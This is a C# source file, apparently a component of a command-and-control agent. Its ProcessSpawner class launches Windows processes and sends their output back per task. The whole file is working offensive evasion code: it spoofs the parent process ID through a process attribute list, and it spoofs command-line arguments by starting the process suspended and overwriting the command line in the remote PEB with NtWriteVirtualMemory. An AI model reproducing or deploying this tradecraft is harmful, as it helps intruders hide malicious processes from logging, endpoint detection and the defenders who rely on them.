using Agent.Interfaces;
using Agent.Models;
using Microsoft.Win32.SafeHandles;
using System.Collections.Concurrent;
using System.Runtime.InteropServices;
using System.Text;

namespace Agent.Utilities
{
    public class ProcessSpawner : ISpawner, IDisposable
    {
        private const int PipeReadBufferSize = 4096;
        private const int ProcThreadAttributeParentProcess = 0x00020000;
        private const int Utf16CharByteSize = 2;
        private const int CommandLineLengthFieldOffset = 112;
        private const uint WaitObject0 = 0;

        private readonly IMessageManager messageManager;
        private readonly ILogger logger;
        private readonly ConcurrentDictionary<string, SafeProcessHandle> processes = new();

        public ProcessSpawner(IMessageManager messageManager, ILogger logger)
        {
            this.messageManager = messageManager;
            this.logger = logger;
        }

        public Task<bool> Spawn(SpawnOptions opts)
        {
            ArgumentNullException.ThrowIfNull(opts);

            if (string.IsNullOrWhiteSpace(opts.commandline))
            {
                logger?.Debug("Command line cannot be empty.");
                return Task.FromResult(false);
            }

            PruneExitedProcesses();

            bool captureOutput = opts.output && !opts.suspended;
            if (!TryCreateProcess(opts, captureOutput, out Native.PROCESS_INFORMATION pInfo, out IntPtr hStdOutRead))
            {
                return Task.FromResult(false);
            }

            try
            {
                if (!string.IsNullOrEmpty(opts.spoofedcommandline))
                {
                    var spoofStatus = TrySpoofCommandLine(pInfo.hProcess, opts.commandline);
                    if (spoofStatus != Native.NTSTATUS.Success)
                    {
                        logger?.Debug($"[SpoofCommandLine] Failed with status 0x{(uint)spoofStatus:X8}");
                        AbortSpawnedProcess(pInfo.hProcess, hStdOutRead);
                        return Task.FromResult(false);
                    }
                }

                var safeProcessHandle = new SafeProcessHandle(pInfo.hProcess, ownsHandle: true);
                this.processes.AddOrUpdate(opts.task_id, safeProcessHandle, (_, existing) =>
                {
                    existing.Dispose();
                    return safeProcessHandle;
                });

                // Resume when suspended solely for command-line spoofing
                if (!opts.suspended && !string.IsNullOrEmpty(opts.spoofedcommandline))
                {
                    Native.ResumeThread(pInfo.hThread);
                }

                logger?.Debug($"Process Started with ID: {pInfo.dwProcessId}");

                if (captureOutput)
                {
                    StartOutputReader(hStdOutRead, opts.task_id, safeProcessHandle);
                }
                else if (hStdOutRead != IntPtr.Zero)
                {
                    Native.CloseHandle(hStdOutRead);
                }

                return Task.FromResult(true);
            }
            finally
            {
                if (pInfo.hThread != IntPtr.Zero)
                {
                    Native.CloseHandle(pInfo.hThread);
                }
            }
        }

        public bool TryGetHandle(string task_id, out SafeProcessHandle? handle)
        {
            if (this.processes.TryGetValue(task_id, out var candidate) && !candidate.IsInvalid && !candidate.IsClosed)
            {
                handle = candidate;
                return true;
            }

            handle = null;
            return false;
        }

        public void Dispose()
        {
            foreach (var kvp in this.processes)
            {
                if (this.processes.TryRemove(kvp))
                {
                    kvp.Value.Dispose();
                }
            }
        }

        private static void AbortSpawnedProcess(IntPtr processHandle, IntPtr hStdOutRead)
        {
            if (processHandle != IntPtr.Zero)
            {
                Native.TerminateProcess(processHandle, 1);
                Native.CloseHandle(processHandle);
            }

            if (hStdOutRead != IntPtr.Zero)
            {
                Native.CloseHandle(hStdOutRead);
            }
        }

        private void PruneExitedProcesses()
        {
            foreach (var kvp in this.processes)
            {
                SafeProcessHandle handle = kvp.Value;
                if (handle.IsInvalid || handle.IsClosed)
                {
                    this.processes.TryRemove(kvp);
                    continue;
                }

                bool addedRef = false;
                try
                {
                    handle.DangerousAddRef(ref addedRef);
                    if (Native.WaitForSingleObject(handle.DangerousGetHandle(), 0) == WaitObject0 &&
                        this.processes.TryRemove(kvp))
                    {
                        handle.Dispose();
                    }
                }
                catch (ObjectDisposedException)
                {
                    this.processes.TryRemove(kvp);
                }
                finally
                {
                    if (addedRef)
                    {
                        handle.DangerousRelease();
                    }
                }
            }
        }

        private unsafe Native.NTSTATUS TrySpoofCommandLine(IntPtr processHandle, string realCommandLine)
        {
            if (processHandle == IntPtr.Zero || string.IsNullOrEmpty(realCommandLine) || !Environment.Is64BitProcess)
            {
                return Native.NTSTATUS.Error;
            }

            var pbi = new Native.PROCESS_BASIC_INFORMATION();
            uint returnLength = 0;

            uint queryResult = Native.NtQueryInformationProcess(
                processHandle,
                0,
                ref pbi,
                Marshal.SizeOf<Native.PROCESS_BASIC_INFORMATION>(),
                ref returnLength);

            if (queryResult != (uint)Native.NTSTATUS.Success)
            {
                return (Native.NTSTATUS)queryResult;
            }

            if (pbi.PebBaseAddress == IntPtr.Zero)
            {
                return Native.NTSTATUS.Error;
            }

            if (!TryReadRemoteStruct<Native.PEB>(pbi.PebBaseAddress, processHandle, out var peb, out var readStatus))
            {
                return readStatus;
            }

            if (peb.ProcessParameters64 == IntPtr.Zero)
            {
                return Native.NTSTATUS.Error;
            }

            if (!TryReadRemoteStruct<Native.RTL_USER_PROCESS_PARAMETERS>(peb.ProcessParameters64, processHandle, out var procParams, out readStatus))
            {
                return readStatus;
            }

            int originalCommandLength = procParams.CommandLine.Length;
            int cmdLineLength = Utf16CharByteSize * realCommandLine.Length;

            if (originalCommandLength <= 0 || procParams.CommandLine.buffer == IntPtr.Zero || cmdLineLength > originalCommandLength)
            {
                logger?.Debug(
                    $"[SpoofCommandLine] Real command line length ({cmdLineLength} bytes) exceeds spoofed command line buffer length ({originalCommandLength} bytes).");
                return Native.NTSTATUS.Error;
            }

            byte[] buffer = new byte[originalCommandLength];
            Encoding.Unicode.GetBytes(realCommandLine, 0, realCommandLine.Length, buffer, 0);

            uint bytesWritten = 0;
            fixed (byte* pBuffer = buffer)
            {
                Native.NTSTATUS status = Native.NtWriteVirtualMemory(
                    processHandle,
                    procParams.CommandLine.buffer,
                    (IntPtr)pBuffer,
                    (uint)buffer.Length,
                    ref bytesWritten);

                if (status != Native.NTSTATUS.Success)
                {
                    return status;
                }
            }

            ushort newLength = (ushort)cmdLineLength;
            IntPtr commandLineLengthAddr = IntPtr.Add(peb.ProcessParameters64, CommandLineLengthFieldOffset);
            Native.NTSTATUS lengthStatus = Native.NtWriteVirtualMemory(
                processHandle,
                commandLineLengthAddr,
                (IntPtr)(&newLength),
                sizeof(ushort),
                ref bytesWritten);

            if (lengthStatus != Native.NTSTATUS.Success)
            {
                return lengthStatus;
            }

            logger?.Debug($"[RealCommandLine] {realCommandLine}");
            return Native.NTSTATUS.Success;
        }

        private static unsafe bool TryReadRemoteStruct<T>(IntPtr baseAddress, IntPtr handle, out T result, out Native.NTSTATUS status) where T : unmanaged
        {
            result = default;
            uint bytesRead = 0;

            fixed (T* pResult = &result)
            {
                status = Native.NtReadVirtualMemory(
                    handle,
                    baseAddress,
                    (IntPtr)pResult,
                    (uint)sizeof(T),
                    ref bytesRead);
            }

            return status == Native.NTSTATUS.Success && bytesRead == (uint)sizeof(T);
        }

        private bool TryCreatePipe(out IntPtr hStdOutRead, out IntPtr hStdOutWrite)
        {
            var saHandles = new Native.SECURITY_ATTRIBUTES
            {
                nLength = Marshal.SizeOf<Native.SECURITY_ATTRIBUTES>(),
                bInheritHandle = true,
                lpSecurityDescriptor = IntPtr.Zero
            };

            if (!Native.CreatePipe(out hStdOutRead, out hStdOutWrite, ref saHandles, 0))
            {
                hStdOutRead = IntPtr.Zero;
                hStdOutWrite = IntPtr.Zero;
                logger?.Debug($"[CreatePipe] {Marshal.GetLastPInvokeErrorMessage()}");
                return false;
            }

            if (!Native.SetHandleInformation(hStdOutRead, Native.HANDLE_FLAGS.INHERIT, 0))
            {
                logger?.Debug($"[SetHandleInformation] {Marshal.GetLastPInvokeErrorMessage()}");
                Native.CloseHandle(hStdOutRead);
                Native.CloseHandle(hStdOutWrite);
                hStdOutRead = IntPtr.Zero;
                hStdOutWrite = IntPtr.Zero;
                return false;
            }

            return true;
        }

        private bool TryCreateProcess(SpawnOptions opts, bool captureOutput, out Native.PROCESS_INFORMATION pi, out IntPtr hStdOutRead)
        {
            hStdOutRead = IntPtr.Zero;
            pi = new Native.PROCESS_INFORMATION();

            var sInfoEx = new Native.STARTUPINFOEX();
            sInfoEx.StartupInfo.cb = Marshal.SizeOf(sInfoEx);
            sInfoEx.StartupInfo.dwFlags = Native.STARTF_USESHOWWINDOW;

            IntPtr hStdOutWrite = IntPtr.Zero;
            IntPtr hRemoteStdOutWrite = IntPtr.Zero;
            IntPtr lpValue = IntPtr.Zero;
            IntPtr parentHandle = IntPtr.Zero;
            bool attributeListInitialized = false;
            bool result = false;

            try
            {
                if (captureOutput)
                {
                    if (!TryCreatePipe(out hStdOutRead, out hStdOutWrite) ||
                        hStdOutRead == IntPtr.Zero ||
                        hStdOutWrite == IntPtr.Zero)
                    {
                        return false;
                    }

                    sInfoEx.StartupInfo.hStdError = hStdOutWrite;
                    sInfoEx.StartupInfo.hStdOutput = hStdOutWrite;
                    sInfoEx.StartupInfo.dwFlags |= Native.STARTF_USESTDHANDLES;
                }

                if (opts.parent > 0 &&
                    !TryConfigureSpoofedParent(opts.parent, captureOutput, ref sInfoEx, ref lpValue, out parentHandle, ref hStdOutWrite, out hRemoteStdOutWrite, out attributeListInitialized))
                {
                    return false;
                }

                bool hasSpoofedCommand = !string.IsNullOrEmpty(opts.spoofedcommandline);
                string cmdLine = hasSpoofedCommand ? opts.spoofedcommandline : opts.commandline;
                logger?.Debug(hasSpoofedCommand ? $"[Spoofed CommandLine] {cmdLine}" : $"[Real CommandLine] {cmdLine}");

                var flags = Native.CreateProcessFlags.EXTENDED_STARTUPINFO_PRESENT | Native.CreateProcessFlags.CREATE_NEW_CONSOLE;
                if (opts.suspended || hasSpoofedCommand)
                {
                    logger?.Debug("Starting Process Suspended");
                    flags |= Native.CreateProcessFlags.CREATE_SUSPENDED;
                }
                else
                {
                    logger?.Debug("Starting Process");
                }

                result = Native.CreateProcess(
                    null,
                    cmdLine,
                    IntPtr.Zero,
                    IntPtr.Zero,
                    captureOutput,
                    flags,
                    IntPtr.Zero,
                    null,
                    ref sInfoEx,
                    out pi);

                if (!result)
                {
                    logger?.Debug($"[Create Process] {Marshal.GetLastPInvokeErrorMessage()}");
                }
            }
            catch (Exception ex)
            {
                logger?.Debug($"[Create Process] {ex.Message}");
                pi = new Native.PROCESS_INFORMATION();
                result = false;
            }
            finally
            {
                if (attributeListInitialized && sInfoEx.lpAttributeList != IntPtr.Zero)
                {
                    Native.DeleteProcThreadAttributeList(sInfoEx.lpAttributeList);
                }

                if (sInfoEx.lpAttributeList != IntPtr.Zero)
                {
                    Marshal.FreeHGlobal(sInfoEx.lpAttributeList);
                }

                if (lpValue != IntPtr.Zero)
                {
                    Marshal.FreeHGlobal(lpValue);
                }

                // Close duplicated write handle inside the spoofed parent so the reader observes EOF on child exit
                if (hRemoteStdOutWrite != IntPtr.Zero && parentHandle != IntPtr.Zero)
                {
                    IntPtr unused = IntPtr.Zero;
                    Native.DuplicateHandle(parentHandle, hRemoteStdOutWrite, IntPtr.Zero, ref unused, 0, false, Native.DUPLICATE_CLOSE_SOURCE);
                }

                if (parentHandle != IntPtr.Zero)
                {
                    Native.CloseHandle(parentHandle);
                }

                // Always close local write end so the reader observes EOF on child exit
                if (hStdOutWrite != IntPtr.Zero)
                {
                    Native.CloseHandle(hStdOutWrite);
                }

                if (!result && hStdOutRead != IntPtr.Zero)
                {
                    Native.CloseHandle(hStdOutRead);
                    hStdOutRead = IntPtr.Zero;
                }
            }

            return result;
        }

        private void StartOutputReader(IntPtr hStdOutRead, string taskId, SafeProcessHandle processHandle)
        {
            _ = Task.Run(async () =>
            {
                try
                {
                    if (hStdOutRead == IntPtr.Zero)
                    {
                        messageManager.WriteComplete(taskId);
                        return;
                    }

                    using var safeReadHandle = new SafeFileHandle(hStdOutRead, ownsHandle: true);
                    using var stream = new FileStream(safeReadHandle, FileAccess.Read, PipeReadBufferSize, isAsync: false);
                    using var reader = new StreamReader(stream, detectEncodingFromByteOrderMarks: true);

                    char[] buf = new char[PipeReadBufferSize];
                    int charsRead;
                    while ((charsRead = await reader.ReadAsync(buf, 0, buf.Length).ConfigureAwait(false)) > 0)
                    {
                        messageManager.WriteNdJson(
                            taskId,
                            new StreamOutputChunk { Stream = "stdout", Text = new string(buf, 0, charsRead) },
                            StructuredOutputJsonContext.Default.StreamOutputChunk);
                    }

                    messageManager.WriteComplete(taskId);
                }
                catch (Exception ex)
                {
                    messageManager.WriteNdJsonError(taskId, ex.Message, "process_output_error", completed: true);
                }
                finally
                {
                    this.processes.TryRemove(new KeyValuePair<string, SafeProcessHandle>(taskId, processHandle));
                    processHandle.Dispose();
                }
            });
        }

        private bool TryConfigureSpoofedParent(
            int parentPid,
            bool captureOutput,
            ref Native.STARTUPINFOEX siEx,
            ref IntPtr lpValueProc,
            out IntPtr parentHandle,
            ref IntPtr hStdOutWrite,
            out IntPtr hRemoteStdOutWrite,
            out bool attributeListInitialized)
        {
            parentHandle = IntPtr.Zero;
            hRemoteStdOutWrite = IntPtr.Zero;
            attributeListInitialized = false;
            IntPtr lpSize = IntPtr.Zero;

            bool success = Native.InitializeProcThreadAttributeList(IntPtr.Zero, 1, 0, ref lpSize);
            if (success || lpSize == IntPtr.Zero)
            {
                logger?.Debug($"[InitializeProcThreadAttributeList] {Marshal.GetLastPInvokeErrorMessage()}");
                return false;
            }

            siEx.lpAttributeList = Marshal.AllocHGlobal(lpSize);
            if (!Native.InitializeProcThreadAttributeList(siEx.lpAttributeList, 1, 0, ref lpSize))
            {
                logger?.Debug($"[InitializeProcThreadAttributeList2] {Marshal.GetLastPInvokeErrorMessage()}");
                return false;
            }
            attributeListInitialized = true;

            parentHandle = Native.OpenProcess(
                Native.ProcessAccessFlags.CreateProcess | Native.ProcessAccessFlags.DuplicateHandle,
                false,
                parentPid);

            if (parentHandle == IntPtr.Zero)
            {
                logger?.Debug($"[OpenProcess] {Marshal.GetLastPInvokeErrorMessage()}");
                return false;
            }

            // Must persist until DeleteProcThreadAttributeList is called by caller's finally
            lpValueProc = Marshal.AllocHGlobal(IntPtr.Size);
            Marshal.WriteIntPtr(lpValueProc, parentHandle);

            if (!Native.UpdateProcThreadAttribute(
                siEx.lpAttributeList,
                0,
                (IntPtr)ProcThreadAttributeParentProcess,
                lpValueProc,
                (IntPtr)IntPtr.Size,
                IntPtr.Zero,
                IntPtr.Zero))
            {
                logger?.Debug($"[UpdateProcThreadAttribute] {Marshal.GetLastPInvokeErrorMessage()}");
                return false;
            }

            if (captureOutput)
            {
                success = Native.DuplicateHandle(
                    Native.GetCurrentProcess(),
                    hStdOutWrite,
                    parentHandle,
                    ref hRemoteStdOutWrite,
                    0,
                    true,
                    Native.DUPLICATE_CLOSE_SOURCE | Native.DUPLICATE_SAME_ACCESS);

                // DUPLICATE_CLOSE_SOURCE closes hStdOutWrite in this process regardless of success or failure
                hStdOutWrite = IntPtr.Zero;

                if (!success)
                {
                    logger?.Debug($"[DuplicateHandle] {Marshal.GetLastPInvokeErrorMessage()}");
                    return false;
                }

                siEx.StartupInfo.hStdError = hRemoteStdOutWrite;
                siEx.StartupInfo.hStdOutput = hRemoteStdOutWrite;
            }

            return true;
        }
    }
}
